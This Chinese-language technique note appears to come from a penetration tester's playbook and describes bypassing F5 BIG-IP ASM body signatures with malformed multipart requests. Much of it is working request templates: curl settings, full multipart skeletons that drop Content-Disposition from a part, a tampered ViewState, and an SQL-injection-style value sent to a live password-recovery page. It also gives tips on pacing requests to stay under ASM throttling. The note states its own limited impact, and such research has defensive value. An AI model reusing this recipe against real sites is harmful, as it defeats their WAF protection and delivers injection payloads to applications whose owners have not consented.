# F5 BIG-IP ASM 请求体签名 fail-open：缺 Content-Disposition 的 multipart 绕过 9819

> 一句话：ASM 的 POST 体签名只对「它能完整解析」的 multipart 生效；一旦某个 part 缺
> `Content-Disposition`，ASM 解析失败后 **fail-open**（放弃体检查而不是拒绝），
> 请求带完整源站头直达 ASP.NET，篡改的 `__VIEWSTATE` / 业务参数正常进入 `Request.Form`。
>
> 影响边界：**只是边缘控制绕过原语**。投递物能否造成实际危害取决于应用层；
> 本库两次实测分别落在登录页与找回口令页，均未取得数据/会话/权限。

---

## 0. 适用前提

1. 前置 F5 BIG-IP ASM，正常请求可通，但某类 POST 命中固定长度拦截页
   （本例：`HTTP 200 / 9819B / <title>Solicitud Rechazada</title>`）。
2. 源站为 IIS + ASP.NET WebForms（响应含 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` /
   `__EVENTVALIDATION`），且带 `X-OneAgent-JS-Injection: true`、
   `Set-Cookie: dtCookie=…`、`Set-Cookie: TS0xxxxxxx=…`（Dynatrace OneAgent + F5 会话 cookie）。
   这些头是「到了源站」的判据，拦截页上**一个都没有**。
3. 需要把被体签名拦下的内容送进源站（ViewState 篡改、业务参数注入、上传等）。
4. 同一 ASM 策略常保护多个 vhost，本手法已在两个不同 vhost / 两个不同页面复核。

## 1. 客户端开关

```bash
UA='Mozilla/5.0 (compatible; probe)'
# 直连（无代理），限速 ≥2.5s/请求，单线程
curl -sS -k --noproxy '*' --max-time 20 -H "User-Agent: $UA" ...
```

| 开关 | 作用 | 不加的后果 |
|---|---|---|
| `--noproxy '*'` | 绕过本机 fake-ip / 企业代理 | 拿到代理页 → 假 200 / 假 9819 |
| `--path-as-is` | 本手法不需要，但同一目标做路径类测试时必带 | 路径变体被 curl 本地归一化 |
| 间隔 ≥2.5s | ASM 会按频率加严 | 基线也开始漂移，判据混乱 |

若用 raw socket / 最小 TLS 客户端（可精确控制 CRLF 与畸形 part，推荐）：
TLS1.2 + `ECDHE-RSA-AES256-SHA@SECLEVEL=1`，`SNI=<目标域>`，
可避免 curl 对 multipart 的规范化。

## 2. 第 0 步：取 fresh 隐藏字段（同时作为「源站可达」基线）

```http
GET /mdu/login/login.aspx HTTP/1.1
Host: <HOST>
User-Agent: <任意>
Accept: text/html
```

期望：

```
HTTP/1.1 200 OK
Content-Length: 17754
X-OneAgent-JS-Injection: true
Set-Cookie: dtCookie=...
Set-Cookie: TS0xxxxxxx=...
```

正文含：

```
name="__VIEWSTATE" value="/wEPDwUKLTg1..."   (本例 3456B)
name="__EVENTVALIDATION" value="..."
```

> 每次都要重新取，ViewState 是页面级状态，过期/复用会引入噪声。

## 3. 三态对照（本手法的全部核心）

### 3.1 基线 A：urlencoded 体被体签名拦下

```
POST /mdu/login/login.aspx HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: <N>

__EVENTTARGET=&__EVENTARGUMENT=&__VIEWSTATE=<原值第2个base64字符翻转，/wEP→/gEP>&__VIEWSTATEGENERATOR=...&__EVENTVALIDATION=<原值>&hdnSecLabel=...&hdpass=&secLogin_userName_ClientState=&secLogin_password_ClientState=&secLogin$pass=&hdnMostrarUbicacion=
```

期望：`200 / 9819B`，响应头**仅**
`Cache-Control / Connection / Content-Type / Pragma / Content-Length`，
正文 `Solicitud Rechazada` ⇒ ASM 拦截，请求未到源站。

同一 `__VIEWSTATE` 值后面还会复用，用来做 A/B/C 对照（只改 Content-Type 与 part 结构）。

### 3.2 基线 B：**全规范** multipart 同样被拦（关键的阴性对照）

```
Content-Type: multipart/form-data; boundary="zz q b0undary7a1"

--zz q b0undary7a1
Content-Disposition: form-data; name="__VIEWSTATE"

<同一篡改值>
--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTVALIDATION"

<原值>
--zz q b0undary7a1
Content-Disposition: form-data; name="secLogin$userName"

zzqprobe123
--zz q b0undary7a1--          ← 每个 part 都有 Content-Disposition
```

期望：仍是 `200 / 9819B` / 无源站头。

> 这一步很多资料会省略。它证明「换 Content-Type 不够」——
> **必须**让 ASM 解析失败，才能触发 fail-open。

### 3.3 绕过 C：从第 4 个 part 起去掉 Content-Disposition

```
POST /mdu/login/login.aspx HTTP/1.1
Host: <HOST>
Content-Type: multipart/form-data; boundary="zz q b0undary7a1"
Content-Length: <N>

--zz q b0undary7a1\r\n
Content-Disposition: form-data; name="__VIEWSTATE"\r\n
\r\n
<同一篡改值>\r\n
--zz q b0undary7a1\r\n
Content-Disposition: form-data; name="__EVENTVALIDATION"\r\n
\r\n
<原值>\r\n
--zz q b0undary7a1\r\n
Content-Disposition: form-data; name="secLogin$userName"\r\n
\r\n
zzqprobe123\r\n
--zz q b0undary7a1\r\n
name="__EVENTTARGET"\r\n
\r\n
\r\n
--zz q b0undary7a1\r\n
name="secLogin$password"\r\n
\r\n
\r\n
...（第 4 个 part 起全部只有裸 name= 行）...
--zz q b0undary7a1--
```

期望：

```
HTTP/1.1 200 OK
Content-Length: 17912
Content-Type: text/html; charset=utf-8
X-OneAgent-JS-Injection: true
X-ruxit-JS-Agent: true
Set-Cookie: dtCookie=...
Set-Cookie: TS0xxxxxxx=...
```

正文含 `Nombre de Usuario y/o Contraseña Incorrecto`，
且 `secLogin$userName value="zzqprobe123"` 被回显 ⇒ **ASM 体签名被绕过，请求到了 ASP.NET**。

要点：
- 畸形 part 里的字段**仍然生效**（`__EVENTTARGET`、`secLogin$password` 都进了
  `Request.Form`，只是没有可见差异）——这正是 ASE/ASP.NET 与 ASM 解析器行为不一致处；
- 本例 body 里**没有** `__EVENTTARGET` 值，但页面仍是 postback，说明
  `__VIEWSTATE` 被应用层接受并参与处理（见第 4 步隔离）。

## 4. 决定性隔离：证明投递物真的进了 `Request.Form`

同一畸形 multipart，只改 `__VIEWSTATE`，其余完全不变：

| 变体 | 期望 | 说明 |
|---|---|---|
| 篡改值（单字节翻转） | 200 / 17912B，登录错误 + 用户名回显，postback | 篡改 ViewState 被处理 |
| 去掉 `__VIEWSTATE` | 200 / 17755B，GET 新页形态，**非 postback** | 排除「畸形体自己触发 postback」 |
| 原样合法值 | 200 / 17838B，返回 `__VIEWSTATE`=3508B、`inputCell=12` | 通道有效，状态被载入 |
| 篡改/截断/`AAAA` | 返回 `__VIEWSTATE`=3516–3536B、`inputCell=16` | 空状态 |

只有「postback 只能由 `__VIEWSTATE` 触发」+「合法值时状态确实被载入」两个方向都成立，
才能说绕过通道把内容送进了应用层，而不是应用层本来就在回显。

## 5. 阴性边界（决定这条绕过能走多远）

- 篡改的 `__VIEWSTATE` 全程**零** `Validation of viewstate MAC failed` /
  `ViewStateException` / `The viewstate is invalid`，只有静默降级；
  ⇒ 无法确认 `ViewStateMac` 全局关闭/密钥泄露，反序列化维不可观测，不要外推成「可 RCE」。
- 所有 part 都规范（含只有最后一个 part 畸形）→ 重新 9819。
  ⇒ 触发条件明确是「至少一个 part 缺 `Content-Disposition`」，不是任意 multipart。
- 拦截页判据必须看**响应头**：只看正文长度会漏掉被 ASM 改写的情况。

## 6. 常见失败原因

1. 只换 `Content-Type` 为 multipart 但 part 全规范 → 仍被 9819（最常见误判「换体类型没用」）。
2. 畸形程度不够：只去掉最后一个 part 的 `Content-Disposition`，或只改分号/引号 → 本例仍被拦。
3. boundary 与正文不一致、用了 LF 而不是 CRLF → ASM 与 IIS 双双解析失败，源站回 400/500。
4. 走本机代理 → 拿到代理页，误判 fail-open 成功。
5. 用过期 ViewState（GET 两次页面、拿旧的） → 源站回 500 黄页或空状态，看起来像「绕过有效但没用」。
6. 连发过快触发 ASM 加严，基线也变成非 9819，整张对照矩阵失真。
7. 该原语是策略/部署特定的：换到别的路径（例如某些 JSON API、Keycloak DCR 端点）可能按 Content-Type 整体 9819，不要无脑横移。

## 7. 与其他 F5 绕过的关系

同目标/同组件已另有两类手法，互不替代：

- **字面 URI 签名**（`;/`、`%20/` 路径变体）——只影响路径维，且本例 source 未归一化，仅换来源站指纹；
  其阴性对照里记录过「multipart 全规范 → 仍 9819」，本条正是该阴性的突破条件。
- **URL×方法 ACL**（GET/POST 拦、换 PATCH）——只影响方法维。
- **本条**：请求体维。三条正交，遇到「路径放行但体被拦」时用本条。

## 8. 影响定性（务必按此边界汇报）

- 成立：边缘体签名对该 vhost 的**所有 POST 端点**形同失效（同一畸形体可搬运任意字段），
  可绕过「基于请求体内容」的 ASM 签名/规则。
- 不成立（本例实测）：未取得数据、会话、权限、命令回显；
  ViewState 反序列化不可观测；不对目标整体安全性下结论。

## 9. 第二 vhost 复核：找回口令页（业务字段注入 + 应用层校验器回显）

### 9.1 场景与字段

同一 ASM 策略下的另一个 ASP.NET WebForms 站点，匿名找回口令页：

```http
GET /Pages/Common/ForgotPassword.aspx HTTP/1.1
Host: <HOST>
User-Agent: <任意>
Accept: text/html
```

期望 `200 / ~44459B`，正文含：

```
__VIEWSTATE（本例 748B）、__VIEWSTATEGENERATOR、__EVENTVALIDATION
ctl00$MainHolder$DocumentTypeIndex=3
ctl00$MainHolder$AttemptNumber=0
postback 目标：__EVENTTARGET=ctl00$MainHolder$btnNext
业务字段：ctl00$MainHolder$DocumentationNumberTextBox（DNI）、
          ctl00$MainHolder$ddlDocumentType=4、ctl00$MainHolder$txtChannelsKey
```

### 9.2 三态（与第 3 节同构）

1) `application/x-www-form-urlencoded`，DNI = `88888887' AND '1'='1`
   → `200 / 9819B`、`Solicitud Rechazada`、无 `X-OneAgent` / `dtCookie` / `TS*`（负控 A）。
2) 同一体改成**全规范** multipart（每个 part 都带 `Content-Disposition`）
   → 仍 `200 / 9819B`（负控 B）。
3) 同一体改成畸形 multipart：**前 3 个 part 规范**（`__EVENTTARGET` / `__VIEWSTATE` /
   `__EVENTVALIDATION`），**第 4 个 part 只写裸 `name="zzqpad"` + PAD**，
   其后的业务字段（DNI、`txtChannelsKey`）仍为规范 part
   → `200 / 44985B`、`X-OneAgent-JS-Injection: true`。

### 9.3 请求骨架（第 3 态）

```http
POST /Pages/Common/ForgotPassword.aspx HTTP/1.1
Host: <HOST>
Content-Type: multipart/form-data; boundary="zz q b0undary7a1"
Content-Length: <N>

--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTTARGET"

ctl00$MainHolder$btnNext
--zz q b0undary7a1
Content-Disposition: form-data; name="__VIEWSTATE"

<748B 原值>
--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTVALIDATION"

<原值>
--zz q b0undary7a1
name="zzqpad"

PAD
--zz q b0undary7a1
Content-Disposition: form-data; name="ctl00$MainHolder$DocumentationNumberTextBox"

88888887' AND '1'='1
--zz q b0undary7a1
Content-Disposition: form-data; name="ctl00$MainHolder$txtChannelsKey"


--zz q b0undary7a1--
```

### 9.4 判据升级与新增结论

- 回显可见应用层校验器：
  `DocumentValidator` →「El documento debe tener al menos 3 dígitos」，
  `DocumentNumberExistsCustomValidator` →「Los datos ingresados no son válidos」。
  这些文案只可能由源站 ASP.NET 业务逻辑产生 ⇒ 被 9819 拦下的体内容原样进入 `Request.Form`
  并被校验器读取。
- **畸形 part 不必在尾部**：中间插一个裸 `name=` part 即可触发 fail-open，
  且其后所有规范 part 的字段仍然生效 ⇒ 可以精确选择投递字段，不必把全部字段畸形化。
- 判据从「登录错误/用户名回显」升级为「应用层校验文案」：不再依赖 ViewState MAC 是否报错，
  任何业务校验消息（必填、格式、存在性）出现都算通道成立的强证据。
- 同一畸形体在两个 vhost（登录页、找回口令页）都复现 ⇒ 该 ASM 策略的体签名 fail-open
  与具体 vhost/页面无关，是策略级问题。
- 补充实测：无 Cookie 的全新会话复用他人会话的 ViewState 也返回 200/44913B 并执行同一业务校验，
  说明该找回校验第 1 步匿名可直达（ViewState 未与会话严格绑定），但这属于应用层现象，
  不等于可越权。

### 9.5 影响

成立：边缘体签名对这两个 vhost 的 POST 端点失效，SQL 样业务字段可原样投递到 ASP.NET。
不成立：该 SQL 样值未造成报错/回显差异（应用层参数化或校验器先拦），未取得数据、会话、权限。